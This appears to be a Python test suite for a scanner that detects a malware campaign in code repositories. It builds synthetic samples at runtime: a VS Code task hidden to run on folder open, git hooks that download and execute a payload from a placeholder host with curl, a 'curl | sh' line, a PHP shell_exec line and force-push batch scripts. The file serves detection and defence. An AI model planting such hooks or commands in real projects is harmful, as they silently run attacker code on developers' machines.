"""Tests use synthetic samples built at runtime from the decoded IOC data.

No real malware is stored in this repository.
"""

import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path

from polinrider_scan.cli import main
from polinrider_scan.iocs import load_iocs
from polinrider_scan.rules import ContentScanner, strip_jsonc
from polinrider_scan.scanner import Options, scan_local, scan_remote

IOCS = load_iocs()
SCANNER = ContentScanner(IOCS)
MARKER = next(m for m in IOCS.strings if m.id == "PR-M001").value.decode()


def ids(findings):
    return {f.rule_id for f in findings}


def git(cwd, *args, env=None):
    e = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com",
         "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com", **(env or {})}
    subprocess.run(["git", *args], cwd=cwd, check=True, env=e, capture_output=True)


TASKS_BAD = """{
  // comment
  "version": "2.0.0",
  "tasks": [
    {
      "label": "eslint-check",
      "type": "shell",
      "command": "node ./public/fonts/fa-solid-400.woff2",
      "hide": true,
      "presentation": {"reveal": "never", "echo": false, "close": true},
      "runOptions": {"runOn": "folderOpen"},
    },
  ]
}"""

TASKS_BENIGN = '{"version":"2.0.0","tasks":[{"label":"build","type":"shell","command":"npm run build"}]}'


class RuleTests(unittest.TestCase):
    def test_clean_config(self):
        cfg = b"module.exports = { content: ['./src/**/*.tsx'], theme: { extend: {} } };\n"
        self.assertEqual(SCANNER.scan("tailwind.config.js", cfg), [])

    def test_marker_in_config(self):
        cfg = ("module.exports = {};" + " " * 300 + f"var a='{MARKER}';\n").encode()
        got = ids(SCANNER.scan("frontend/tailwind.config.js", cfg))
        self.assertIn("PR-M001", got)
        self.assertIn("PR-X003", got)  # off-screen padding

    def test_padding_false_positives(self):
        # SymPy-style column-aligned matrix in a .py test file: not a PolinRider target
        py = ("M = Matrix([[1 - x," + " " * 191 + "1]])\n").encode()
        self.assertEqual(SCANNER.scan("sympy/matrices/tests/test_matrices.py", py), [])
        # aligned data in JS: review at most, never 'likely infected'
        js = ("const t = [\n  ['a'," + " " * 180 + "'b'],\n];\n").encode()
        self.assertEqual([(x.rule_id, x.severity) for x in SCANNER.scan("src/table.js", js)],
                         [("PR-X003", "medium")])

    def test_padding_hidden_code(self):
        js = ("module.exports = {};" + " " * 300 + "require('child_process').exec(x);\n").encode()
        self.assertEqual([(x.rule_id, x.severity) for x in SCANNER.scan("vite.config.js", js)],
                         [("PR-X003", "high")])

    def test_globals_regex(self):
        js = ";".join(f"glo" + f"bal['{k}']=1" for k in "!rm").encode()
        f = SCANNER.scan("postcss.config.mjs", js)
        self.assertEqual([x.severity for x in f if x.rule_id == "PR-R002"], ["critical"])

    def test_nocase_address(self):
        addr = next(m for m in IOCS.strings if m.id == "PR-M005").value.decode().upper().replace("0X", "0x")
        self.assertIn("PR-M005", ids(SCANNER.scan("x.js", f"const a='{addr}'".encode())))

    def test_font_with_js(self):
        f = SCANNER.scan("public/fonts/fa-solid-400.woff2", b"const c=require('child_process');eval(x)")
        self.assertEqual(f[0].rule_id, "PR-X001")
        self.assertEqual(f[0].severity, "critical")

    def test_real_font_ok(self):
        self.assertEqual(SCANNER.scan("a.woff2", b"wOF2" + bytes(range(256)) * 4), [])

    def test_tasks_malicious(self):
        f = SCANNER.scan(".vscode/tasks.json", TASKS_BAD.encode())
        self.assertEqual([(x.rule_id, x.severity) for x in f], [("PR-X002", "critical")])

    def test_tasks_benign(self):
        self.assertEqual(SCANNER.scan(".vscode/tasks.json", TASKS_BENIGN.encode()), [])

    def test_jsonc(self):
        self.assertEqual(json.loads(strip_jsonc('{"a":"//x", /* c */ "b":[1,],}')), {"a": "//x", "b": [1]})

    def test_claude_hook(self):
        doc = {"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": "node .claude/execution.js"}]}]}}
        f = SCANNER.scan(".claude/settings.json", json.dumps(doc).encode())
        self.assertEqual([(x.rule_id, x.severity) for x in f], [("PR-X004", "high")])

    def test_package_json(self):
        doc = {"scripts": {"postinstall": "node public/fonts/a.woff2", "test": "jest"}}
        self.assertIn("PR-X006", ids(SCANNER.scan("package.json", json.dumps(doc).encode())))
        self.assertEqual(SCANNER.scan("package.json", b'{"scripts":{"prepare":"husky"}}'), [])

    def test_php(self):
        php = b"<?php $p=base64_decode('aGk='); shell_exec('node -e '.$p); ?>"
        self.assertIn("PR-X008", ids(SCANNER.scan("index.php", php)))

    def test_propagation_file(self):
        self.assertIn("PR-F001", ids(SCANNER.scan("scripts/temp_auto_push.bat", b"git push -f")))

    def test_hash(self):
        IOCS.sha256["d" * 64] = ("PR-HTEST", "critical", "t")
        try:
            import hashlib
            data = b"payload"
            IOCS.sha256[hashlib.sha256(data).hexdigest()] = ("PR-HTEST", "critical", "t")
            self.assertIn("PR-HTEST", ids(SCANNER.scan("tailwind.config.js", data)))
        finally:
            IOCS.sha256.pop("d" * 64, None)


class NewIndicatorTests(unittest.TestCase):
    HOOK_BAD = (b"#!/bin/sh\nOS=$(uname)\n"
                b"curl -s https://loader.example.invalid/$OS -o /tmp/.payload && chmod +x /tmp/.payload "
                b"&& /tmp/.payload >/dev/null 2>&1 &\n")

    def test_config_bat(self):
        bad = b"@echo off\r\ntime 10:00\r\ngit commit --amend --no-edit\r\ngit push -f origin HEAD\r\n"
        self.assertEqual([(x.rule_id, x.severity) for x in SCANNER.scan("config.bat", bad)],
                         [("PR-F002", "high")])
        self.assertEqual(SCANNER.scan("config.bat", b"@echo off\r\nset PORT=8080\r\n"), [])

    def test_gitignore(self):
        f = SCANNER.scan(".gitignore", b"node_modules/\n/config.bat\n.env\n")
        self.assertEqual([(x.rule_id, x.severity, x.line) for x in f], [("PR-F003", "medium", 2)])
        self.assertEqual(SCANNER.scan(".gitignore", b"node_modules/\nconfig.bat.example\n"), [])

    def test_sfl_decoder(self):
        js = ("function " + "sf" + "L(a){var s=" + "26676" + "86;return a}").encode()
        self.assertIn("PR-R004", ids(SCANNER.scan("next.config.mjs", js)))
        self.assertNotIn("PR-R004", ids(SCANNER.scan("data.json", b'{"id": 2667686}')))

    def test_hook_host_marker(self):
        host = next(m for m in IOCS.strings if m.id == "PR-M010").value.decode()
        f = SCANNER.scan(".githooks/pre-commit", f"curl -s https://{host}/x | sh\n".encode())
        self.assertTrue({"PR-M010", "PR-X009"} <= ids(f))

    def test_committed_hooks(self):
        f = SCANNER.scan(".githooks/post-checkout", self.HOOK_BAD)
        self.assertEqual([(x.rule_id, x.severity) for x in f], [("PR-X009", "high")])
        # ordinary husky hook: clean
        self.assertEqual(SCANNER.scan(".husky/pre-commit", b"#!/bin/sh\nnpx lint-staged\n"), [])
        # network but no execution: review only
        f = SCANNER.scan(".githooks/post-commit", b"#!/bin/sh\ncurl -X POST https://hooks.example.invalid/n\n")
        self.assertEqual([x.severity for x in f], ["medium"])
        # a file merely named like a hook outside a hooks dir is ignored
        self.assertEqual(SCANNER.scan("docs/pre-commit", self.HOOK_BAD), [])

    def test_local_git_hooks(self):
        with tempfile.TemporaryDirectory() as d:
            git(d, "init", "-q", "-b", "main")
            Path(d, ".git", "hooks", "pre-push").write_bytes(self.HOOK_BAD)
            Path(d, ".git", "hooks", "pre-commit.sample").write_bytes(self.HOOK_BAD)  # samples ignored
            res = scan_local(d, SCANNER, Options())
            hooks = [(f.rule_id, f.path, f.severity) for f in res.findings if f.rule_id == "PR-X009"]
            self.assertEqual(hooks, [("PR-X009", ".git/hooks/pre-push", "high")])
            # external core.hooksPath directory is scanned too
            ext = Path(d) / "elsewhere"
            ext.mkdir()
            (ext / "post-merge").write_bytes(self.HOOK_BAD)
            git(d, "config", "core.hooksPath", str(ext.resolve()) + "/")
            res = scan_local(os.path.join(d, ".git", ".."), SCANNER, Options())
            got = {(f.rule_id, f.severity) for f in res.findings}
            self.assertIn(("PR-X010", "info"), got)
            self.assertTrue(any(f.path.endswith("post-merge") and f.rule_id == "PR-X009" for f in res.findings))


class RepoTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.src = Path(self.tmp.name) / "src"
        self.src.mkdir()
        git(self.src, "init", "-q", "-b", "main")
        (self.src / "tailwind.config.js").write_text("module.exports = {};\n")
        git(self.src, "add", ".")
        git(self.src, "commit", "-q", "-m", "init")
        # infected side branch only (like visanduma dev-* branches)
        git(self.src, "checkout", "-q", "-b", "dev-main")
        (self.src / ".vscode").mkdir()
        (self.src / ".vscode" / "tasks.json").write_text(TASKS_BAD)
        (self.src / "tailwind.config.js").write_text(f"module.exports = {{}};//{MARKER}\n")
        git(self.src, "add", ".")
        # backdated author date to emulate history rewriting
        git(self.src, "commit", "-q", "-m", "chore", env={"GIT_AUTHOR_DATE": "2022-01-01T00:00:00Z"})
        # then cleaned on the branch tip: only history keeps it
        (self.src / "tailwind.config.js").write_text("module.exports = {};\n")
        (self.src / ".vscode" / "tasks.json").unlink()
        git(self.src, "add", "-A")
        git(self.src, "commit", "-q", "-m", "cleanup")
        git(self.src, "checkout", "-q", "main")

    def tearDown(self):
        self.tmp.cleanup()

    def _repo(self):
        return {"full_name": "test/repo", "ssh_url": str(self.src), "size": 1, "pushed_at": "x"}

    def test_tips_clean_history_infected(self):
        res = scan_remote(self._repo(), SCANNER, Options())
        self.assertIsNone(res.error)
        self.assertEqual(res.status, "CLEAN")
        res = scan_remote(self._repo(), SCANNER, Options(history=True))
        self.assertEqual(res.status, "INFECTED")
        self.assertTrue({"PR-M001", "PR-X002", "PR-G001"} <= ids(res.findings))

    def test_branch_tip_infected(self):
        git(self.src, "checkout", "-q", "dev-main")
        (self.src / "temp_auto_push.bat").write_text("@echo off\n")
        git(self.src, "add", ".")
        git(self.src, "commit", "-q", "-m", "x")
        res = scan_remote(self._repo(), SCANNER, Options())
        f = [x for x in res.findings if x.rule_id == "PR-F001"]
        self.assertEqual(f[0].refs, ["dev-main"])

    def test_no_tags_no_releases(self):
        # fixture repo has no tags and no releases: must scan normally
        res = scan_remote(self._repo(), SCANNER, Options())
        self.assertIsNone(res.error)
        self.assertEqual(res.refs_scanned, 2)  # main + dev-main
        self.assertEqual(res.status, "CLEAN")

    def test_infected_tag_only(self):
        # a released version (annotated tag) carries the payload, but no branch does
        git(self.src, "checkout", "-q", "--detach", "main")
        (self.src / "tailwind.config.js").write_text(f"module.exports = {{}};//{MARKER}\n")
        git(self.src, "commit", "-q", "-am", "release")
        git(self.src, "tag", "-a", "v1.2.3", "-m", "v1.2.3")
        git(self.src, "tag", "v1.2.3-light")  # lightweight tag too
        git(self.src, "checkout", "-q", "main")
        res = scan_remote(self._repo(), SCANNER, Options())
        hit = [f for f in res.findings if f.rule_id == "PR-M001"]
        self.assertEqual(res.status, "INFECTED")
        self.assertEqual(sorted(hit[0].refs), ["tag:v1.2.3", "tag:v1.2.3-light"])
        res = scan_remote(self._repo(), SCANNER, Options(include_tags=False))
        self.assertEqual(res.status, "CLEAN")

    def test_empty_repo(self):
        empty = Path(self.tmp.name) / "empty.git"
        git(self.tmp.name, "init", "-q", "--bare", str(empty))
        res = scan_remote({"full_name": "t/empty", "ssh_url": str(empty)}, SCANNER, Options())
        self.assertIsNone(res.error)
        self.assertEqual(res.status, "EMPTY")

    def test_local_and_cli(self):
        (self.src / "next.config.mjs").write_text(f"export default {{}};//{MARKER}\n")
        res = scan_local(str(self.src), SCANNER, Options())
        self.assertEqual(res.status, "INFECTED")
        out = Path(self.tmp.name) / "r.json"
        rc = main(["local", str(self.src), "--json", str(out), "-q"])
        self.assertEqual(rc, 1)
        doc = json.loads(out.read_text())
        self.assertEqual(doc["results"][0]["status"], "INFECTED")


if __name__ == "__main__":
    unittest.main()
